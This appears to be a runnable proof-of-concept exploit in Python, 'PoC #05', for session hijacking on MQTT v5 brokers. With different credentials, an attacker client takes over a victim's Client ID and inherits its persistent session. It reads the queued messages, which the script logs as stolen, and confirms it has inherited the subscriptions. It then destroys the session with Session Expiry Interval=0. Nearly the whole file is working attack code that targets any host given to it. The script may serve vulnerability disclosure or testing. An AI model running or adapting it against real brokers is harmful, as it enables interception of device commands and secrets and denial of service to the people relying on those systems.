#!/usr/bin/env python3
"""
PoC #05 — MQTT v5 Session Hijack via Client ID Takeover

Vulnerability:
  An attacker with DIFFERENT credentials can connect using another client's
  Client ID with Clean Start=0 and inherit the victim's persistent session —
  including all queued QoS 1/2 messages and active subscriptions. The attacker
  then sends DISCONNECT with Session Expiry Interval=0 to permanently destroy
  the session.

  This achieves three impacts simultaneously:
    - CONFIDENTIALITY: attacker reads victim's queued messages
    - INTEGRITY:       attacker inherits victim's subscriptions (verified)
    - AVAILABILITY:    session destroyed, victim loses all state

Usage:
  # Dual-user mode (proves cross-user attack):
  python poc.py --host <broker> --port 8883 --tls \\
                --username <victim_user> --password <victim_pass> \\
                --attacker-username <attacker_user> --attacker-password <attacker_pass>

  # Single-user mode (fallback):
  python poc.py --host <broker> --port 8883 --tls --username <u> --password <p>

Requirements:
  pip install paho-mqtt
"""

import argparse
import json
import ssl
import sys
import threading
import time
from datetime import datetime, timezone

try:
    import paho.mqtt.client as mqtt
    from paho.mqtt.enums import CallbackAPIVersion
    from paho.mqtt.properties import Properties
    from paho.mqtt.packettypes import PacketTypes
    CBV1 = CallbackAPIVersion.VERSION1
except ImportError:
    print("[ERROR] pip install paho-mqtt")
    sys.exit(1)

SEP = "=" * 70
VICTIM_ID = "victim-session-01"
TOPIC = "sensor/device-a/commands"
QOS = 1


def ts():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def log(msg):
    print(f"  [{ts()}] {msg}")


def banner(title):
    print(f"\n{SEP}\n  {title}\n{SEP}")


def extract_sp(flags):
    """Extract Session Present as int from various paho-mqtt flag formats."""
    if isinstance(flags, dict):
        return int(flags.get('session present', 0))
    if hasattr(flags, 'session_present'):
        return int(flags.session_present)
    return int(flags)


def make_client(args, client_id, role="victim", protocol=mqtt.MQTTv5):
    """Create a paho client. role controls which credentials are used."""
    c = mqtt.Client(CBV1, client_id=client_id, protocol=protocol)
    c._connect_timeout = 30
    if args.tls:
        if args.ca_cert or args.client_cert:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            if args.ca_cert:
                ctx.load_verify_locations(args.ca_cert)
            else:
                ctx.load_default_certs()
            if args.client_cert and args.client_key:
                ctx.load_cert_chain(args.client_cert, args.client_key)
            c.tls_set_context(ctx)
        else:
            c.tls_set()

    if role == "attacker" and getattr(args, 'attacker_username', None):
        c.username_pw_set(args.attacker_username, args.attacker_password)
    elif args.username:
        c.username_pw_set(args.username, args.password)
    return c


# ── Phase 1: Control Test (no attack) ─────────────────────────────

def control_test(args):
    """Control: victim creates session, goes offline, reconnects and gets messages."""
    banner("CONTROL TEST (no attack — baseline)")

    log("Step 1: Victim creates persistent session")
    victim = make_client(args, VICTIM_ID, role="victim")
    props_clean = Properties(PacketTypes.CONNECT)
    props_clean.SessionExpiryInterval = 0
    victim.connect(args.host, args.port, clean_start=True, properties=props_clean)
    victim.loop_start()
    time.sleep(1)
    victim.disconnect()
    victim.loop_stop()
    time.sleep(1)

    victim = make_client(args, VICTIM_ID, role="victim")
    props_persist = Properties(PacketTypes.CONNECT)
    props_persist.SessionExpiryInterval = 3600

    connected = threading.Event()
    subscribed = threading.Event()
    ctrl_sp = [None]

    def on_connect(c, u, flags, rc, properties=None):
        sp = extract_sp(flags)
        ctrl_sp[0] = sp
        log(f"Victim CONNACK: rc={rc}, session_present={sp}")
        connected.set()

    def on_subscribe(c, u, mid, rc, properties=None):
        subscribed.set()

    victim.on_connect = on_connect
    victim.on_subscribe = on_subscribe
    victim.connect(args.host, args.port, clean_start=False, properties=props_persist)
    victim.loop_start()
    if not connected.wait(timeout=10):
        log("[ERROR] Victim could not connect")
        victim.loop_stop()
        return None, None
    time.sleep(0.5)
    victim.subscribe(TOPIC, qos=QOS)
    subscribed.wait(timeout=5)
    log(f"Victim '{VICTIM_ID}' subscribed to '{TOPIC}' (QoS {QOS})")

    disc_props = Properties(PacketTypes.DISCONNECT)
    victim.disconnect(properties=disc_props)
    victim.loop_stop()
    time.sleep(2)
    log("Victim disconnected. Session persists on broker.")

    log("Step 2: Publish messages while victim is offline")
    messages = [
        {"seq": 1, "cmd": "read_register", "addr": 40001},
        {"seq": 2, "cmd": "write_coil", "addr": 100, "value": True},
        {"seq": 3, "cmd": "emergency_stop", "auth_token": "tok_SECRET_789"},
    ]
    publisher = make_client(args, "msg-publisher", role="victim")
    publisher.connect(args.host, args.port, clean_start=True)
    publisher.loop_start()
    time.sleep(1)
    for m in messages:
        publisher.publish(TOPIC, json.dumps(m), qos=QOS)
        time.sleep(0.3)
    time.sleep(1)
    publisher.disconnect()
    publisher.loop_stop()
    log(f"Published {len(messages)} QoS 1 messages")

    log("Step 3: Victim reconnects (no attacker)")
    victim2 = make_client(args, VICTIM_ID, role="victim")
    props2 = Properties(PacketTypes.CONNECT)
    props2.SessionExpiryInterval = 3600

    received = []
    done = threading.Event()
    reconnect_sp = [None]

    def on_connect2(c, u, flags, rc, properties=None):
        sp = extract_sp(flags)
        reconnect_sp[0] = sp
        log(f"Victim reconnect CONNACK: rc={rc}, session_present={sp}")

    def on_message2(c, u, msg):
        received.append(msg.payload.decode())
        log(f"[CONTROL] Victim received: {msg.payload.decode()}")
        if len(received) >= len(messages):
            done.set()

    victim2.on_connect = on_connect2
    victim2.on_message = on_message2
    victim2.connect(args.host, args.port, clean_start=False, properties=props2)
    victim2.loop_start()
    done.wait(timeout=10)
    time.sleep(1)

    cleanup_props = Properties(PacketTypes.DISCONNECT)
    cleanup_props.SessionExpiryInterval = 0
    victim2.disconnect(properties=cleanup_props)
    victim2.loop_stop()

    log(f"Control result: {len(received)}/{len(messages)} messages received")
    return len(received), len(messages)


# ── Phase 2: Attack Test ──────────────────────────────────────────

def attack_test(args):
    """Attack: hijack session, steal messages, verify subscription inheritance, destroy."""
    banner("ATTACK TEST")

    has_separate_user = bool(getattr(args, 'attacker_username', None))
    if has_separate_user:
        log(f"Mode: DUAL USER (victim={args.username}, attacker={args.attacker_username})")
    else:
        log("Mode: SINGLE USER (attacker reuses victim's credentials)")

    log("Step 1: Victim creates persistent session")
    victim = make_client(args, VICTIM_ID, role="victim")
    props_clean = Properties(PacketTypes.CONNECT)
    props_clean.SessionExpiryInterval = 0
    victim.connect(args.host, args.port, clean_start=True, properties=props_clean)
    victim.loop_start()
    time.sleep(1)
    victim.disconnect()
    victim.loop_stop()
    time.sleep(1)

    victim = make_client(args, VICTIM_ID, role="victim")
    props_persist = Properties(PacketTypes.CONNECT)
    props_persist.SessionExpiryInterval = 3600

    connected = threading.Event()
    subscribed = threading.Event()

    def on_connect(c, u, flags, rc, properties=None):
        sp = extract_sp(flags)
        log(f"Victim CONNACK: rc={rc}, session_present={sp}")
        connected.set()

    def on_subscribe(c, u, mid, rc, properties=None):
        subscribed.set()

    victim.on_connect = on_connect
    victim.on_subscribe = on_subscribe
    victim.connect(args.host, args.port, clean_start=False, properties=props_persist)
    victim.loop_start()
    if not connected.wait(timeout=10):
        log("[ERROR] Victim could not connect")
        victim.loop_stop()
        return None
    time.sleep(0.5)
    victim.subscribe(TOPIC, qos=QOS)
    subscribed.wait(timeout=5)
    log(f"Victim '{VICTIM_ID}' subscribed to '{TOPIC}' (QoS {QOS})")

    disc_props = Properties(PacketTypes.DISCONNECT)
    victim.disconnect(properties=disc_props)
    victim.loop_stop()
    time.sleep(2)
    log("Victim disconnected. Session persists.")

    log("Step 2: Publish messages while victim offline")
    messages = [
        {"seq": 1, "type": "alert", "msg": "pressure threshold exceeded", "value": 142.3},
        {"seq": 2, "type": "config", "api_key": "sk-PRODUCTION-KEY-2026"},
        {"seq": 3, "type": "command", "target": "valve-7", "action": "close"},
    ]
    publisher = make_client(args, "msg-publisher", role="victim")
    publisher.connect(args.host, args.port, clean_start=True)
    publisher.loop_start()
    time.sleep(1)
    for m in messages:
        publisher.publish(TOPIC, json.dumps(m), qos=QOS)
        time.sleep(0.3)
    time.sleep(1)
    log(f"Published {len(messages)} QoS 1 messages (containing sensitive data)")

    log("Step 3: ATTACKER connects with victim's ClientID (Clean Start=0)")
    if has_separate_user:
        log(f"  Attacker using DIFFERENT username: {args.attacker_username}")
    attacker = make_client(args, VICTIM_ID, role="attacker")
    att_props = Properties(PacketTypes.CONNECT)
    att_props.SessionExpiryInterval = 3600

    stolen = []
    all_stolen = threading.Event()
    att_sp = [None]

    def on_att_connect(c, u, flags, rc, properties=None):
        sp = extract_sp(flags)
        att_sp[0] = sp
        log(f"Attacker CONNACK: rc={rc}, session_present={sp}")
        if sp:
            log("[!] Session Present=1 → attacker inherited victim's session!")
        else:
            log("[X] Session Present=0 → no session inherited")

    def on_att_message(c, u, msg):
        payload = msg.payload.decode()
        stolen.append(payload)
        log(f"[STOLEN] {msg.topic}: {payload}")
        if len(stolen) >= len(messages):
            all_stolen.set()

    attacker.on_connect = on_att_connect
    attacker.on_message = on_att_message
    attacker.connect(args.host, args.port, clean_start=False, properties=att_props)
    attacker.loop_start()
    all_stolen.wait(timeout=10)
    time.sleep(2)

    log("Step 3b: Verify subscription inheritance (publish NEW message)")
    sub_inherited = [False]
    new_msg_event = threading.Event()
    probe_payload = json.dumps({"seq": 99, "type": "probe", "purpose": "subscription_inheritance_test"})

    original_on_msg = attacker.on_message

    def on_att_message_probe(c, u, msg):
        payload = msg.payload.decode()
        if '"seq": 99' in payload or '"seq":99' in payload:
            sub_inherited[0] = True
            log(f"[INHERITED] Attacker received NEW message via inherited subscription: {payload}")
            new_msg_event.set()
        else:
            original_on_msg(c, u, msg)

    attacker.on_message = on_att_message_probe

    publisher.publish(TOPIC, probe_payload, qos=QOS)
    log("  Probe message published via existing publisher connection")

    new_msg_event.wait(timeout=10)
    time.sleep(1)

    publisher.disconnect()
    publisher.loop_stop()

    if sub_inherited[0]:
        log("[PASS] Subscription inheritance confirmed — attacker receives new messages")
    else:
        log("[INFO] Subscription inheritance not confirmed within timeout")

    log("Step 4: Attacker destroys session (DISCONNECT expiry=0)")
    destroy_props = Properties(PacketTypes.DISCONNECT)
    destroy_props.SessionExpiryInterval = 0
    attacker.disconnect(properties=destroy_props)
    attacker.loop_stop()
    time.sleep(2)
    log("Session destroyed by attacker.")

    log("Step 5: Victim reconnects")
    victim2 = make_client(args, VICTIM_ID, role="victim")
    props2 = Properties(PacketTypes.CONNECT)
    props2.SessionExpiryInterval = 3600

    victim_received = []
    victim_done = threading.Event()
    victim_sp = [None]

    def on_victim_connect(c, u, flags, rc, properties=None):
        sp = extract_sp(flags)
        victim_sp[0] = sp
        log(f"Victim reconnect CONNACK: rc={rc}, session_present={sp}")

    def on_victim_message(c, u, msg):
        victim_received.append(msg.payload.decode())
        if len(victim_received) >= len(messages):
            victim_done.set()

    victim2.on_connect = on_victim_connect
    victim2.on_message = on_victim_message
    victim2.connect(args.host, args.port, clean_start=False, properties=props2)
    victim2.loop_start()
    victim_done.wait(timeout=8)
    time.sleep(1)

    cleanup_props = Properties(PacketTypes.DISCONNECT)
    cleanup_props.SessionExpiryInterval = 0
    victim2.disconnect(properties=cleanup_props)
    victim2.loop_stop()

    log(f"Victim received after attack: {len(victim_received)}/{len(messages)}")

    return {
        "stolen": stolen,
        "victim_received": victim_received,
        "att_sp": att_sp[0],
        "victim_sp": victim_sp[0],
        "total_messages": len(messages),
        "sub_inherited": sub_inherited[0],
        "dual_user": has_separate_user,
    }


def main():
    parser = argparse.ArgumentParser(
        description="PoC #05 — MQTT v5 Session Hijack via Client ID Takeover")
    parser.add_argument("--host", required=True)
    parser.add_argument("--port", type=int, default=1883)
    parser.add_argument("--tls", action="store_true")
    parser.add_argument("--username", default=None, help="Victim username")
    parser.add_argument("--password", default=None, help="Victim password")
    parser.add_argument("--attacker-username", default=None,
                        help="Attacker username (different from victim)")
    parser.add_argument("--attacker-password", default=None,
                        help="Attacker password")
    parser.add_argument("--ca-cert", default=None)
    parser.add_argument("--client-cert", default=None)
    parser.add_argument("--client-key", default=None)
    args = parser.parse_args()

    banner("PoC #05 — Session Hijack via Client ID Takeover")
    log(f"Target: {args.host}:{args.port} (TLS={args.tls})")
    if args.attacker_username:
        log(f"Victim user:   {args.username}")
        log(f"Attacker user: {args.attacker_username}")
    elif args.username:
        log(f"Auth:          {args.username} (single-user mode)")

    ctrl_recv, ctrl_total = control_test(args)
    if ctrl_recv is None:
        log("[ERROR] Control test failed, cannot proceed")
        return 1

    result = attack_test(args)
    if result is None:
        log("[ERROR] Attack test failed")
        return 1

    stolen = result["stolen"]
    victim_recv = result["victim_received"]
    att_sp = result["att_sp"]
    victim_sp = result["victim_sp"]
    atk_total = result["total_messages"]
    sub_inherited = result["sub_inherited"]
    dual_user = result["dual_user"]

    banner("SUMMARY")
    log(f"Control test: victim got {ctrl_recv}/{ctrl_total} messages")
    log(f"Attack test:")
    log(f"  Authentication mode:           {'DUAL (different users)' if dual_user else 'SINGLE (same user)'}")
    log(f"  Attacker Session Present:      {att_sp} (1 = inherited session)")
    log(f"  Messages STOLEN by attacker:   {len(stolen)}/{atk_total}")
    log(f"  Subscription inherited:        {'YES' if sub_inherited else 'NO/TIMEOUT'}")
    log(f"  Victim messages after attack:  {len(victim_recv)}/{atk_total}")
    log(f"  Victim Session Present after:  {victim_sp} (0 = session destroyed)")

    if ctrl_recv == ctrl_total and len(stolen) > 0 and len(victim_recv) == 0:
        log("")
        log("[VULNERABILITY CONFIRMED]")
        log("")
        log("Session hijack achieved all three impacts:")
        log("  1. CONFIDENTIALITY: Attacker read victim's queued messages")
        log(f"     → {len(stolen)} messages stolen (containing sensitive data)")
        log(f"  2. INTEGRITY: Attacker inherited victim's subscriptions: {'CONFIRMED' if sub_inherited else 'not verified'}")
        log("  3. AVAILABILITY: Session destroyed, victim lost all state")
        log(f"     → Victim got 0 messages on reconnect, Session Present={victim_sp}")
        if dual_user:
            log("")
            log(f"CRITICAL: Attack succeeded with a DIFFERENT username ({args.attacker_username}).")
            log("  Client ID is NOT bound to authenticated identity.")
        log("")
        log("Root cause: Client ID is NOT bound to authenticated identity.")
        log("Any client with valid credentials can use any Client ID.")
        return 0
    elif ctrl_recv == 0 and len(stolen) == 0:
        log("")
        log("[NOT APPLICABLE] Platform does not support offline message queuing")
        return 1
    elif len(stolen) > 0:
        log("")
        log("[PARTIAL] Attacker stole messages but session destruction unclear")
        return 0
    elif len(stolen) == 0 and ctrl_recv > 0:
        log("")
        log("[NOT VULNERABLE] Attacker could not inherit victim's session")
        log("  Platform may bind Client ID to authenticated identity.")
        return 1
    else:
        log("")
        log("[INCONCLUSIVE] Unexpected results — manual analysis needed")
        return 1


if __name__ == "__main__":
    sys.exit(main())
